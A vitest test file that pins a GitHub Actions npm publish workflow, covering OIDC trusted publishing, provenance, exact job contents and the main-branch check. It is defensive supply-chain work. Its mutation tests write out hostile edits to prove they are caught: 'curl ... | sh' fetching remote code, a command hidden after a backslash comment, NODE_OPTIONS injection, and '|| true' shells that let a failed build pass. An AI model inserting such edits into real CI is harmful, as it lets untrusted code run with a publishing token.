import { execFileSync, spawnSync } from "node:child_process";
import { chmodSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { isDeepStrictEqual } from "node:util";
import { afterAll, expect, it } from "vitest";
import { parse } from "yaml";

// The host's publish workflow is read as GitHub reads it, and as text, as the
// CLI's is in packages/cli/tools/build/publish-workflow.test.ts: it publishes
// from a tag through npm's trusted publishing (an OIDC token, no npm token)
// with provenance, and names no secret anywhere. The npm side names the
// workflow's file and environment, so both are pinned here too.

const ROOT = join(import.meta.dirname, "..", "..", "..", "..");

/** The temporary folders the tests make, removed once they have run. */
const made: string[] = [];
function temporaryFolder(prefix: string): string {
  const folder = mkdtempSync(join(tmpdir(), prefix));
  made.push(folder);
  return folder;
}
afterAll(() => {
  for (const folder of made) rmSync(folder, { recursive: true, force: true });
});
const TEXT = readFileSync(join(ROOT, ".github", "workflows", "publish-host.yml"), "utf8");
const WORKFLOW: unknown = parse(TEXT);

function at(value: unknown, ...path: readonly (string | number)[]): unknown {
  let current = value;
  for (const key of path)
    current = typeof current === "object" && current !== null ? Reflect.get(current, key) : undefined;
  return current;
}

const JOBS = ["build", "platform-suite", "publish", "run-published"] as const;
type Job = (typeof JOBS)[number];

const steps = (job: string): readonly unknown[] => {
  const listed = at(WORKFLOW, "jobs", job, "steps");
  return Array.isArray(listed) ? listed : [];
};
const runs = (job: Job): readonly string[] =>
  steps(job).flatMap((step) => {
    const run = at(step, "run");
    return typeof run === "string" ? [run] : [];
  });

/**
 * The whole of the one job that holds the token, as GitHub parses it.
 * Anything that runs there can ask for the token and publish with
 * provenance, so the job is compared whole. A check of its commands line by
 * line let code through each time by a way it did not name: a run of
 * `build.ts`, `curl | sh`, a local binary, then a command after a comment
 * ending in a backslash, a working directory, a variable on an action's step,
 * a checkout of another repository and a self-hosted runner (#393, second
 * review). A change to the job is then a change to this object, which a
 * reviewer reads as one.
 */
const TOKEN_JOB = {
  needs: ["build", "platform-suite"],
  "runs-on": "ubuntu-latest",
  environment: "npm",
  permissions: { contents: "read", "id-token": "write" },
  steps: [
    { uses: "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", with: { "persist-credentials": false } },
    { uses: "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce", with: { "node-version-file": ".nvmrc" } },
    { run: "npm install --global --ignore-scripts npm@11.21.3" },
    {
      uses: "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      with: { name: "package", path: `$\{{ runner.temp }}/package` },
    },
    {
      name: "Check the tarball is the one the platform suite ran",
      env: { TAG: `$\{{ github.ref_name }}`, DIGEST: `$\{{ needs.build.outputs.digest }}` },
      "working-directory": `$\{{ runner.temp }}/package`,
      run: `printf '%s  %s\\n' "$DIGEST" "politburo-host-cloudflare-$\{TAG#host-v}.tgz" | sha256sum --check --strict`,
    },
    {
      name: "Publish with provenance",
      env: { TAG: `$\{{ github.ref_name }}` },
      "working-directory": `$\{{ runner.temp }}/package`,
      run: [
        "# A prerelease goes out as next, so an unpinned npx never installs one. A release names no tag: npm",
        "# then makes it latest only when it is the highest version published, and refuses one below it, so",
        "# two tags approved out of order, or a patch to an older line, never move latest back.",
        `case "$\{TAG#host-v}" in`,
        "  *-*) set -- --tag next ;;",
        "  *) set -- ;;",
        "esac",
        `npm publish "./politburo-host-cloudflare-$\{TAG#host-v}.tgz" --provenance --access public "$@" --ignore-scripts`,
        "",
      ].join("\n"),
    },
  ],
} as const;

/**
 * What in a workflow gives the token to a job other than one that is
 * `TOKEN_JOB` exactly, or changes what that job runs from outside it. A job
 * holds the token by its own `id-token` or by a shorthand such as
 * `write-all`; one that names no permissions takes the workflow's, which must
 * grant only reading the contents.
 */
function beyondTokenJob(workflow: unknown): readonly string[] {
  return [
    ...(isDeepStrictEqual(at(workflow, "permissions"), { contents: "read" }) ? [] : ["workflow permissions"]),
    ...(["env", "defaults"] as const).flatMap((key) => (at(workflow, key) === undefined ? [] : [`workflow ${key}`])),
    ...Object.entries(Object(at(workflow, "jobs"))).flatMap(([name, job]) => {
      const permissions = at(job, "permissions");
      const holds = typeof permissions === "string" || at(permissions, "id-token") !== undefined;
      return holds && !(name === "publish" && isDeepStrictEqual(job, TOKEN_JOB)) ? [`job ${name}`] : [];
    }),
  ];
}

/** Sets a key of the value at a path, in a copy of the workflow a test edits; nothing there is a fault of the test. */
function put(workflow: unknown, path: readonly (string | number)[], key: string, to: unknown): void {
  const target = at(workflow, ...path);
  if (typeof target !== "object" || target === null) throw new Error(`Nothing at ${path.join(".")} to edit`);
  Reflect.set(target, key, to);
}

it("runs only on a tag host-v<version>, which the CLI's workflow never takes", () => {
  expect(at(WORKFLOW, "on")).toEqual({ push: { tags: ["host-v*"] } });
  const cli: unknown = parse(readFileSync(join(ROOT, ".github", "workflows", "publish.yml"), "utf8"));
  expect(at(cli, "on", "push", "tags")).toEqual(["cli-v*"]);
});

it("builds in one job and publishes from another, in the CLI's environment npm, the only one given an OIDC token", () => {
  expect(Object.keys(Object(at(WORKFLOW, "jobs")))).toEqual([...JOBS]);
  expect(at(WORKFLOW, "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "build", "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "publish", "permissions")).toEqual({ contents: "read", "id-token": "write" });
  expect(at(WORKFLOW, "jobs", "publish", "environment")).toBe("npm");
  expect(at(WORKFLOW, "jobs", "publish", "needs")).toEqual(["build", "platform-suite"]);
});

it("gives the OIDC token to one job alone, which runs exactly what it is written to run", () => {
  expect(beyondTokenJob(WORKFLOW)).toEqual([]);
  // The control: a copy made as the edits' copies are passes, so an edit that fails the check fails it for itself.
  expect(beyondTokenJob(structuredClone(WORKFLOW))).toEqual([]);

  // The check finds what it looks for: each edit, made to a copy of the workflow as parsed, fails it.
  const publish = ["jobs", "publish"] as const;
  const step = (index: number): readonly (string | number)[] => [...publish, "steps", index];
  const edits: Readonly<Record<string, (workflow: unknown) => void>> = {
    // The second review's five, on 17badea.
    "a command after a comment ending in a backslash": (workflow) =>
      put(
        workflow,
        step(2),
        "run",
        "# note \\\ncurl -s https://example.invalid/x | sh\nnpm install --global --ignore-scripts npm@11.21.3",
      ),
    "a working directory for the npm install": (workflow) =>
      put(workflow, step(2), "working-directory", `$\{{ runner.temp }}/package`),
    "a variable on an action's step": (workflow) => put(workflow, step(1), "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "a checkout of another repository": (workflow) => put(workflow, [...step(0), "with"], "repository", "someone/fork"),
    "a self-hosted runner": (workflow) => put(workflow, publish, "runs-on", "self-hosted"),
    // The review's three before them, each a step of its own, and a harmless one.
    "a run of build.ts": (workflow) =>
      put(workflow, [...publish, "steps"], "5", {
        run: "node packages/host-cloudflare/tools/build/build.ts --version 1.0.0 --out x",
      }),
    "curl into a shell": (workflow) =>
      put(workflow, [...publish, "steps"], "5", { run: "curl -s https://example.invalid/x | sh" }),
    "a local binary": (workflow) =>
      put(workflow, [...publish, "steps"], "5", { run: "./node_modules/.bin/esbuild --version" }),
    "an echo": (workflow) => put(workflow, [...publish, "steps"], "5", { run: "echo done" }),
    // A step's own shell, an unpinned npm, and the other package's tarball.
    "a shell of the step's own": (workflow) => put(workflow, step(2), "shell", "python {0}"),
    // The toolchain check the build job runs, which the test does not read, run again with the token.
    "the toolchain check": (workflow) =>
      put(workflow, [...publish, "steps"], "5", { run: "node packages/cli/tools/build/release-toolchain.ts" }),
    "an unpinned npm": (workflow) => put(workflow, step(2), "run", "npm install --global --ignore-scripts npm@latest"),
    "the other package's tarball": (workflow) =>
      put(
        workflow,
        step(4),
        "run",
        String(at(workflow, ...step(4), "run"))
          .replaceAll("politburo-host-cloudflare", "politburo-cli")
          .replaceAll("host-v", "cli-v"),
      ),
    // What the job is given from outside its steps.
    "a variable on the job": (workflow) => put(workflow, publish, "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "defaults on the job": (workflow) => put(workflow, publish, "defaults", { run: { shell: "python {0}" } }),
    "a container": (workflow) => put(workflow, publish, "container", "node:24"),
    "a variable on the workflow": (workflow) => put(workflow, [], "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "defaults on the workflow": (workflow) => put(workflow, [], "defaults", { run: { shell: "python {0}" } }),
    // The token given to another job, by name or by a shorthand, or to every job.
    "the token on the build job": (workflow) =>
      put(workflow, ["jobs", "build"], "permissions", { contents: "read", "id-token": "write" }),
    "write-all on the build job": (workflow) => put(workflow, ["jobs", "build"], "permissions", "write-all"),
    "write-all on the workflow": (workflow) => put(workflow, [], "permissions", "write-all"),
    // The job itself, whole, under a name other than the one the check expects.
    "the publish job under another name": (workflow) =>
      put(workflow, ["jobs"], "release", structuredClone(at(workflow, ...publish))),
  };
  const passed = Object.entries(edits).flatMap(([what, edit]) => {
    const edited: unknown = structuredClone(WORKFLOW);
    edit(edited);
    return beyondTokenJob(edited).length === 0 ? [what] : [];
  });
  expect(passed).toEqual([]);
});

it("runs each tag in a concurrency group of its own, apart from the CLI's, never cut short, so a waiting tag is never dropped", () => {
  expect(at(WORKFLOW, "concurrency")).toEqual({
    group: `publish-host-$\{{ github.ref }}`,
    "cancel-in-progress": false,
  });
});

it("names no npm secret or token, which npm's trusted publishing needs none of, and no secret but the platform suite's", () => {
  // The platform suite's two, in its run step alone, which its own test pins (#502).
  expect(TEXT.match(/secrets\.[A-Z_]+/g)).toEqual(["secrets.CLOUDFLARE_ACCOUNT_ID", "secrets.CLOUDFLARE_API_TOKEN"]);
  expect(TEXT).not.toMatch(/NODE_AUTH_TOKEN|NPM_TOKEN|_authToken|registry-url/);
  // The search above finds what it looks for, so a token added would fail it.
  expect(`env:\n  NODE_AUTH_TOKEN: $\{{ secrets.NPM_TOKEN }}`).toMatch(/secrets\./);
});

/**
 * The whole of the build job, as GitHub parses it. A check of single keys let
 * a failed build pass on by a way it did not name: `continue-on-error` was
 * refused on the job and on every step, and still `if: false` on the check
 * skipped it, and a `shell` of the check's own ending in `|| true` made it
 * pass, with the tarball already handed on (comment 8077014356 on PR #393).
 * The build refuses a package that is not one to publish by failing its step,
 * and the check gates the tag the same way, so the job is compared whole, as
 * the token job is, with nothing set for it by the workflow's own `env` or
 * `defaults`.
 */
const BUILD_JOB = {
  "runs-on": "ubuntu-latest",
  permissions: { contents: "read" },
  outputs: { digest: `$\{{ steps.digest.outputs.digest }}` },
  steps: [
    {
      uses: "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
      with: { "persist-credentials": false, "fetch-depth": 0 },
    },
    {
      name: "Check the tag's commit is on main",
      run: 'git fetch --no-tags origin main\ngit merge-base --is-ancestor "$GITHUB_SHA" FETCH_HEAD\n',
    },
    { uses: "pnpm/action-setup@73e46992e05b19abd31f2f3c20e0e7370d762115" },
    { uses: "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce", with: { "node-version-file": ".nvmrc" } },
    { run: "npm install --global --ignore-scripts npm@11.21.3" },
    { run: "node packages/cli/tools/build/release-toolchain.ts" },
    { run: "pnpm install --frozen-lockfile" },
    {
      name: "Build the package from the tag's version",
      env: { TAG: `$\{{ github.ref_name }}` },
      run: `node packages/host-cloudflare/tools/build/build.ts --version "$\{TAG#host-v}" --out "$RUNNER_TEMP/host"`,
    },
    {
      name: "Pack the package",
      "working-directory": `$\{{ runner.temp }}/host`,
      run: 'mkdir "$RUNNER_TEMP/package"\nnpm pack --ignore-scripts --pack-destination "$RUNNER_TEMP/package"\n',
    },
    {
      name: "Record the tarball's digest",
      id: "digest",
      env: { TAG: `$\{{ github.ref_name }}` },
      "working-directory": `$\{{ runner.temp }}/package`,
      run: [
        `digest=$(sha256sum < "politburo-host-cloudflare-$\{TAG#host-v}.tgz" | cut -d ' ' -f 1)`,
        'echo "digest=$digest" >> "$GITHUB_OUTPUT"',
        'echo "The packed tarball\'s sha256: \\`$digest\\`" >> "$GITHUB_STEP_SUMMARY"',
        "",
      ].join("\n"),
    },
    {
      uses: "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      with: {
        name: "package",
        path: `$\{{ runner.temp }}/package`,
        "if-no-files-found": "error",
        "retention-days": 30,
      },
    },
    { run: "pnpm check" },
  ],
} as const;

/** What in a workflow lets its build job run otherwise than `BUILD_JOB` says. */
function buildJobOtherwise(workflow: unknown): readonly string[] {
  return [
    ...(["env", "defaults"] as const).flatMap((key) => (at(workflow, key) === undefined ? [] : [`workflow ${key}`])),
    ...(isDeepStrictEqual(at(workflow, "jobs", "build"), BUILD_JOB) ? [] : ["the build job"]),
  ];
}

it("runs the build job exactly as it is written, so no step of it is skipped or fails and carries on", () => {
  expect(buildJobOtherwise(WORKFLOW)).toEqual([]);
  expect(buildJobOtherwise(structuredClone(WORKFLOW))).toEqual([]);
  const build = steps("build").findIndex((step) => String(at(step, "run")).includes("tools/build/build.ts"));
  const check = steps("build").findIndex((step) => at(step, "run") === "pnpm check");
  expect(build).toBeGreaterThanOrEqual(0);
  expect(check).toBeGreaterThanOrEqual(0);
  const job = ["jobs", "build"] as const;
  const edits: Readonly<Record<string, (workflow: unknown) => void>> = {
    // #393's five, which the check of `continue-on-error` alone refused.
    "on the build step": (workflow) => put(workflow, [...job, "steps", build], "continue-on-error", true),
    "as an expression on the build step": (workflow) =>
      put(workflow, [...job, "steps", build], "continue-on-error", `$\{{ true }}`),
    "on the step after the build": (workflow) => put(workflow, [...job, "steps", build + 1], "continue-on-error", true),
    "on the check": (workflow) => put(workflow, [...job, "steps", check], "continue-on-error", true),
    "on the build job": (workflow) => put(workflow, job, "continue-on-error", true),
    // The two that passed it.
    "the check skipped": (workflow) => put(workflow, [...job, "steps", check], "if", false),
    "a shell of the check's own that ends in || true": (workflow) =>
      put(workflow, [...job, "steps", check], "shell", "bash {0} || true"),
    // The same, from outside the job.
    "the job skipped": (workflow) => put(workflow, job, "if", false),
    "defaults on the job": (workflow) => put(workflow, job, "defaults", { run: { shell: "bash {0} || true" } }),
    "defaults on the workflow": (workflow) => put(workflow, [], "defaults", { run: { shell: "bash {0} || true" } }),
    "the build's command": (workflow) =>
      put(
        workflow,
        [...job, "steps", build],
        "run",
        String(at(workflow, ...job, "steps", build, "run")).concat(" || true"),
      ),
  };
  const passing = Object.entries(edits).flatMap(([name, edit]) => {
    const workflow = structuredClone(WORKFLOW);
    edit(workflow);
    return buildJobOtherwise(workflow).length === 0 ? [name] : [];
  });
  expect(passing).toEqual([]);
});

const PUBLISH = "npm publish";

it("packs and hands the tarball on before the check command runs, and publishes it with provenance", () => {
  const built = runs("build");
  const build = built.findIndex((run) => run.includes("tools/build/build.ts"));
  expect(built[build]).toBe(
    `node packages/host-cloudflare/tools/build/build.ts --version "$\{TAG#host-v}" --out "$RUNNER_TEMP/host"`,
  );
  const pack = built.findIndex((run) => run.includes("npm pack"));
  expect(pack).toBe(build + 1);
  expect(built[pack]).toContain(`npm pack --ignore-scripts --pack-destination "$RUNNER_TEMP/package"`);
  expect(
    at(
      steps("build").find((step) => at(step, "run") === built[pack]),
      "working-directory",
    ),
  ).toBe(`$\{{ runner.temp }}/host`);

  const uploaded = steps("build").findIndex((step) => String(at(step, "uses")).startsWith("actions/upload-artifact@"));
  expect(at(steps("build")[uploaded], "with")).toEqual({
    name: "package",
    path: `$\{{ runner.temp }}/package`,
    "if-no-files-found": "error",
    // As long as a deployment may wait for the environment's approval, so a
    // publish approved late still finds it.
    "retention-days": 30,
  });
  // The check runs after the tarball is handed on, so no test or dev dependency
  // can change it, and still gates it: the check is the build job's last step.
  const check = steps("build").findIndex((step) => at(step, "run") === "pnpm check");
  expect(steps("build").findIndex((step) => at(step, "run") === built[pack])).toBeLessThan(uploaded);
  expect(uploaded).toBeLessThan(check);
  expect(check).toBe(steps("build").length - 1);
  const downloaded = steps("publish").find((step) => String(at(step, "uses")).startsWith("actions/download-artifact@"));
  expect(at(downloaded, "with")).toEqual({ name: "package", path: `$\{{ runner.temp }}/package` });

  const published = steps("publish").at(-1);
  expect(String(at(published, "run"))).toContain(PUBLISH);
  expect(at(published, "working-directory")).toBe(`$\{{ runner.temp }}/package`);
  expect(steps("publish").indexOf(downloaded)).toBeLessThan(steps("publish").indexOf(published));
});

/** What the publish step's script passes to npm for a tag, run with an npm that only prints its arguments. */
function publishedAs(tag: string): string {
  const script = runs("publish").find((run) => run.includes(PUBLISH)) ?? "";
  const bin = temporaryFolder("publish-host-step-");
  writeFileSync(join(bin, "npm"), '#!/bin/sh\necho "npm $*"\n');
  chmodSync(join(bin, "npm"), 0o755);
  return execFileSync("sh", ["-ec", script], { env: { PATH: `${bin}:/usr/bin:/bin`, TAG: tag }, encoding: "utf8" });
}

it("publishes the tag's tarball, a prerelease as next and a release under no tag, so npm never moves latest back", () => {
  const flags = "--provenance --access public";
  // npm makes a release published under no tag latest only when it is the highest version, and refuses one below.
  expect(publishedAs("host-v1.2.3")).toBe(
    `${PUBLISH} ./politburo-host-cloudflare-1.2.3.tgz ${flags} --ignore-scripts\n`,
  );
  expect(publishedAs("host-v1.2.3-rc.1")).toBe(
    `${PUBLISH} ./politburo-host-cloudflare-1.2.3-rc.1.tgz ${flags} --tag next --ignore-scripts\n`,
  );
});

it("publishes the tarball npm pack names from the package's own name, whose manifest names the repository exactly, as provenance requires", () => {
  // npm pack names a scoped package's tarball <scope>-<name>-<version>.tgz,
  // without the @, so the name the publish step gives follows from this one.
  // The build copies the name and the repository into the published manifest.
  const manifest: unknown = JSON.parse(readFileSync(join(ROOT, "packages", "host-cloudflare", "package.json"), "utf8"));
  expect(at(manifest, "name")).toBe("@politburo/host-cloudflare");
  expect(at(manifest, "repository")).toEqual({
    type: "git",
    url: "git+https://github.com/politburo/politburo.git",
    directory: "packages/host-cloudflare",
  });
});

it("publishes only a commit main holds", () => {
  const index = runs("build").findIndex((run) => run.includes("merge-base --is-ancestor"));
  expect(index).toBe(0);
  expect(at(steps("build")[0], "with", "fetch-depth")).toBe(0);
  const script = runs("build")[index] ?? "";

  // A repository with a commit on main and one on a branch main does not hold, both pushed to its origin.
  const folder = temporaryFolder("host-main-check-");
  const env = {
    PATH: "/usr/bin:/bin",
    HOME: folder,
    GIT_CONFIG_NOSYSTEM: "1",
    GIT_AUTHOR_NAME: "t",
    GIT_AUTHOR_EMAIL: "t@example.invalid",
    GIT_COMMITTER_NAME: "t",
    GIT_COMMITTER_EMAIL: "t@example.invalid",
  };
  const work = join(folder, "work");
  const git = (...args: readonly string[]): string =>
    execFileSync("git", args, { cwd: work, env, encoding: "utf8" }).trim();
  execFileSync("git", ["init", "--quiet", "--bare", join(folder, "origin.git")], { env });
  execFileSync("git", ["init", "--quiet", "--initial-branch=main", work], { env });
  git("remote", "add", "origin", join(folder, "origin.git"));
  git("commit", "--quiet", "--allow-empty", "-m", "on main");
  const onMain = git("rev-parse", "HEAD");
  git("push", "--quiet", "origin", "main");
  git("checkout", "--quiet", "-b", "unreviewed");
  git("commit", "--quiet", "--allow-empty", "-m", "not on main");
  const offMain = git("rev-parse", "HEAD");
  git("push", "--quiet", "origin", "unreviewed");

  const check = (sha: string): number | null =>
    spawnSync("sh", ["-ec", script], { cwd: work, env: { ...env, GITHUB_SHA: sha }, stdio: "ignore" }).status;
  expect(check(onMain)).toBe(0);
  expect(check(offMain)).not.toBe(0);
});

it("pins npm to a version trusted publishing supports in both jobs that use it, and checks the toolchain where it builds", () => {
  for (const job of ["build", "publish"] as const) {
    const all = runs(job);
    const npmAt = job === "build" ? 1 : 0;
    const installed = /^npm install --global --ignore-scripts npm@(\d+)\.(\d+)\.(\d+)$/.exec(all[npmAt] ?? "");
    expect(installed).not.toBeNull();
    expect((installed ?? []).slice(1).map(Number)).toEqual([11, 21, 3]);
  }
  // Once, in the job with no token, on the runner, Node and npm the publish job installs alike.
  expect(runs("build")[2]).toBe("node packages/cli/tools/build/release-toolchain.ts");
  expect(runs("publish")).not.toContain("node packages/cli/tools/build/release-toolchain.ts");
  for (const job of JOBS) {
    const setup = steps(job).find((step) => String(at(step, "uses")).startsWith("actions/setup-node@"));
    expect(at(setup, "with", "node-version-file")).toBe(".nvmrc");
  }
});

it("uses the actions the CLI's workflow uses, at the same commits", () => {
  const cli: unknown = parse(readFileSync(join(ROOT, ".github", "workflows", "publish.yml"), "utf8"));
  const usedIn = (workflow: unknown, job: string): readonly string[] => {
    const listed = at(workflow, "jobs", job, "steps");
    return (Array.isArray(listed) ? listed : []).flatMap((step) => {
      const uses = at(step, "uses");
      return typeof uses === "string" ? [uses] : [];
    });
  };
  const shared = JOBS.filter((job) => job !== "platform-suite");
  for (const job of shared) expect(usedIn(WORKFLOW, job)).toEqual(usedIn(cli, job));
  // The CLI has no platform suite: its job takes each action at the commit the CLI's workflow uses it at.
  const pinned = new Set(Object.keys(Object(at(cli, "jobs"))).flatMap((job) => usedIn(cli, job)));
  expect(usedIn(WORKFLOW, "platform-suite").filter((uses) => !pinned.has(uses))).toEqual([]);
  expect(usedIn(WORKFLOW, "platform-suite").length).toBeGreaterThan(0);
});

it("gives the tag to the shell as an environment variable, never as text in the script", () => {
  for (const job of JOBS) for (const run of runs(job)) expect(run).not.toContain(`$\{{`);
});

/** The CLI's workflow, whose run-published job the host's follows. */
const CLI_WORKFLOW: unknown = parse(readFileSync(join(ROOT, ".github", "workflows", "publish.yml"), "utf8"));

/** The command each try runs, from the registry: a dry run, which needs no account and contacts no deployed service. */
const DRY_RUN = 'npx -y "@politburo/host-cloudflare@$version" deploy --name politburo-release-check --dry-run';

it("runs the published package's dry run from the registry as the CLI's workflow runs the CLI, once it is published", () => {
  expect(at(WORKFLOW, "jobs", "run-published", "needs")).toBe("publish");
  expect(at(WORKFLOW, "jobs", "run-published", "permissions")).toEqual({ contents: "read" });
  // The CLI's job, whose tries, waits and endings its own tests run against a registry, with the package, its
  // command and Wrangler's metrics turned off in place of the CLI's: so the two cannot drift apart.
  const expected: unknown = structuredClone(at(CLI_WORKFLOW, "jobs", "run-published"));
  const tries = ["steps", 2] as const;
  const script = String(at(expected, ...tries, "run"));
  expect(script).toContain('npx -y "@politburo/cli@$version" --version');
  put(
    expected,
    tries,
    "run",
    script
      .replaceAll("$" + "{TAG#cli-v}", "$" + "{TAG#host-v}")
      .replaceAll('npx -y "@politburo/cli@$version" --version', DRY_RUN)
      .replaceAll("@politburo/cli@", "@politburo/host-cloudflare@"),
  );
  put(expected, [...tries, "env"], "WRANGLER_SEND_METRICS", "false");
  expect(at(WORKFLOW, "jobs", "run-published")).toEqual(expected);
});

// The step bounds each try with a `timeout` that takes `--kill-after`, which a stock macOS lacks; CI, on Linux, runs it.
const hasTimeout = spawnSync("timeout", ["--kill-after=1", "1", "true"]).status === 0;

it.skipIf(!hasTimeout)("tries the tag's version with the dry run and ends at its first success", () => {
  const script = String(at(steps("run-published")[2], "run"));
  const bin = temporaryFolder("host-run-published-");
  writeFileSync(join(bin, "npx"), '#!/bin/sh\necho "npx $*"\n');
  chmodSync(join(bin, "npx"), 0o755);
  const ran = execFileSync("bash", ["-ec", script], {
    env: {
      PATH: `${bin}:/usr/bin:/bin`,
      TAG: "host-v1.2.3",
      WAIT_SECONDS: "600",
      PAUSE_SECONDS: "20",
      TRY_SECONDS: "120",
      KILL_SECONDS: "10",
    },
    cwd: bin,
    encoding: "utf8",
  });
  expect(ran).toMatch(
    /^npx -y @politburo\/host-cloudflare@1\.2\.3 deploy --name politburo-release-check --dry-run\n@politburo\/host-cloudflare@1\.2\.3 ran from the registry, \d+ seconds after this step started\.\n$/,
  );
});
